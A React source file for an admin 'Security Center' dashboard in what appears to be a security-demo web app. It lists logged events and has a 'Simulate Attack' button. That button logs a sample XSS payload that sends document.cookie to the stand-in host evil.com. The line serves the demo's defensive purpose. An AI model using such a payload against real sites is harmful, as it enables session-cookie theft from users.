'use client';

import { useStore } from '@/store/useStore';
import { Card, CardContent, CardHeader, CardTitle, CardDescription } from '@/components/ui/Card';
import { Badge } from '@/components/ui/Badge';
import { Button } from '@/components/ui/Button';
import { ShieldAlert, ShieldCheck, UserX, AlertTriangle, CreditCard, Activity } from 'lucide-react';
import { RestrictedAccess } from '@/components/auth/RestrictedAccess';
import { ClientDate } from '@/components/ui/ClientDate';
import { useEffect } from 'react';

export default function SecurityDashboardPage() {
  const { securityLogs, xssVulnerableMode, currentUser, checkSession, addSecurityLog } = useStore();

  useEffect(() => {
    checkSession();
  }, [checkSession]);

  if (!currentUser || currentUser.role !== 'ADMIN') {
    return <RestrictedAccess />;
  }

  const getIconForType = (type: string) => {
    switch (type) {
      case 'XSS_ATTEMPT': return <ShieldAlert className="w-5 h-5 text-destructive" />;
      case 'FAILED_LOGIN': return <UserX className="w-5 h-5 text-warning" />;
      case 'SUSPICIOUS_BID': return <AlertTriangle className="w-5 h-5 text-warning" />;
      case 'PAYMENT_TOKENIZED': return <CreditCard className="w-5 h-5 text-success" />;
      default: return <Activity className="w-5 h-5" />;
    }
  };

  const getBadgeVariant = (type: string) => {
    switch (type) {
      case 'XSS_ATTEMPT': return 'destructive';
      case 'FAILED_LOGIN': return 'secondary';
      case 'SUSPICIOUS_BID': return 'outline';
      case 'PAYMENT_TOKENIZED': return 'success';
      default: return 'default';
    }
  };

  const getSeverityBadge = (severity: string) => {
    switch (severity) {
      case 'high': return <Badge variant="destructive" className="h-5 text-[10px]">High</Badge>;
      case 'medium': return <Badge variant="warning" className="h-5 text-[10px] bg-warning text-warning-foreground">Medium</Badge>;
      case 'low': return <Badge variant="secondary" className="h-5 text-[10px]">Low</Badge>;
      default: return null;
    }
  };

  const simulateAttack = () => {
    addSecurityLog('XSS_ATTEMPT', 'Simulated XSS attack detected from unknown origin', {
      input: '<script>fetch("http://evil.com?cookie=" + document.cookie)</script>',
      mode: xssVulnerableMode ? 'vulnerable' : 'safe',
      severity: 'high'
    });
  };

  return (
    <div className="container mx-auto px-4 py-8">
      <div className="flex flex-col md:flex-row md:items-center justify-between mb-8 gap-4">
        <div>
          <h1 className="text-3xl font-bold tracking-tight flex items-center gap-2">
            <Activity className="h-8 w-8 text-primary" />
            Security Center
          </h1>
          <p className="text-muted-foreground mt-1">Real-time monitoring of security events and anomalies.</p>
        </div>
        
        <div className="flex items-center gap-3 bg-card p-3 rounded-lg border border-border shadow-sm">
          <div className="text-sm font-medium">System Status:</div>
          {xssVulnerableMode ? (
            <Badge variant="destructive" className="flex items-center gap-1">
              <ShieldAlert className="w-3 h-3" /> VULNERABLE
            </Badge>
          ) : (
            <Badge variant="success" className="flex items-center gap-1">
              <ShieldCheck className="w-3 h-3" /> SECURE
            </Badge>
          )}
        </div>
      </div>
      
      <div className="flex justify-end mb-4">
        <Button onClick={simulateAttack} variant="outline" className="border-destructive/50 text-destructive hover:bg-destructive/10">
          <ShieldAlert className="w-4 h-4 mr-2" />
          Simulate Attack
        </Button>
      </div>

      <div className="grid grid-cols-1 md:grid-cols-4 gap-6 mb-8">
        <Card>
          <CardContent className="p-6 flex items-center justify-between">
            <div>
              <p className="text-sm font-medium text-muted-foreground">Total Events</p>
              <h3 className="text-3xl font-bold mt-1">{securityLogs.length}</h3>
            </div>
            <div className="h-12 w-12 rounded-full bg-primary/10 flex items-center justify-center">
              <Activity className="h-6 w-6 text-primary" />
            </div>
          </CardContent>
        </Card>
        
        <Card>
          <CardContent className="p-6 flex items-center justify-between">
            <div>
              <p className="text-sm font-medium text-muted-foreground">XSS Blocked</p>
              <h3 className="text-3xl font-bold mt-1">
                {securityLogs.filter(l => l.type === 'XSS_ATTEMPT').length}
              </h3>
            </div>
            <div className="h-12 w-12 rounded-full bg-destructive/10 flex items-center justify-center">
              <ShieldAlert className="h-6 w-6 text-destructive" />
            </div>
          </CardContent>
        </Card>
        
        <Card>
          <CardContent className="p-6 flex items-center justify-between">
            <div>
              <p className="text-sm font-medium text-muted-foreground">Failed Logins</p>
              <h3 className="text-3xl font-bold mt-1">
                {securityLogs.filter(l => l.type === 'FAILED_LOGIN').length}
              </h3>
            </div>
            <div className="h-12 w-12 rounded-full bg-warning/10 flex items-center justify-center">
              <UserX className="h-6 w-6 text-warning" />
            </div>
          </CardContent>
        </Card>
        
        <Card>
          <CardContent className="p-6 flex items-center justify-between">
            <div>
              <p className="text-sm font-medium text-muted-foreground">Payments Tokenized</p>
              <h3 className="text-3xl font-bold mt-1">
                {securityLogs.filter(l => l.type === 'PAYMENT_TOKENIZED').length}
              </h3>
            </div>
            <div className="h-12 w-12 rounded-full bg-success/10 flex items-center justify-center">
              <CreditCard className="h-6 w-6 text-success" />
            </div>
          </CardContent>
        </Card>
      </div>

      <Card>
        <CardHeader>
          <CardTitle>Event Log</CardTitle>
          <CardDescription>Chronological record of system security events.</CardDescription>
        </CardHeader>
        <CardContent>
          {securityLogs.length === 0 ? (
            <div className="text-center py-12 text-muted-foreground">
              <ShieldCheck className="w-12 h-12 mx-auto mb-3 opacity-20" />
              <p>No security events logged yet.</p>
            </div>
          ) : (
            <div className="space-y-4">
              {securityLogs.map((log) => (
                <div 
                  key={log.id} 
                  className={`flex items-start gap-4 p-4 rounded-lg border ${
                    log.severity === 'high' 
                      ? 'bg-destructive/5 border-destructive/30 shadow-[inset_4px_0_0_0_rgba(239,68,68,1)]' 
                      : 'bg-muted/30 border-border'
                  }`}
                >
                  <div className="mt-1 flex-shrink-0">
                    {getIconForType(log.type)}
                  </div>
                  <div className="flex-1 min-w-0">
                    <div className="flex items-center justify-between mb-1">
                      <div className="flex items-center gap-2">
                        <span className="font-semibold">{log.type.replace('_', ' ')}</span>
                        <Badge variant={getBadgeVariant(log.type) as any} className="text-[10px] h-5">
                          {log.type}
                        </Badge>
                        {getSeverityBadge(log.severity)}
                        {log.mode && (
                           <Badge variant={log.mode === 'safe' ? 'success' : 'destructive'} className="text-[10px] h-5 uppercase">
                             {log.mode} mode
                           </Badge>
                        )}
                      </div>
                      <span className="text-xs text-muted-foreground whitespace-nowrap">
                        <ClientDate dateString={log.timestamp} />
                      </span>
                    </div>
                    <p className="text-sm text-foreground break-all">
                      {log.message}
                    </p>
                    {log.input && (
                      <div className="mt-2 text-xs bg-card p-2 rounded border border-border/50 text-muted-foreground">
                        <span className="font-semibold text-foreground block mb-1">Input Payload:</span>
                        <code className="break-all">{log.input}</code>
                      </div>
                    )}
                    {log.details && (
                      <pre className="mt-2 text-xs bg-card p-2 rounded border border-border/50 overflow-x-auto text-muted-foreground">
                        {JSON.stringify(log.details, null, 2)}
                      </pre>
                    )}
                  </div>
                </div>
              ))}
            </div>
          )}
        </CardContent>
      </Card>
    </div>
  );
}
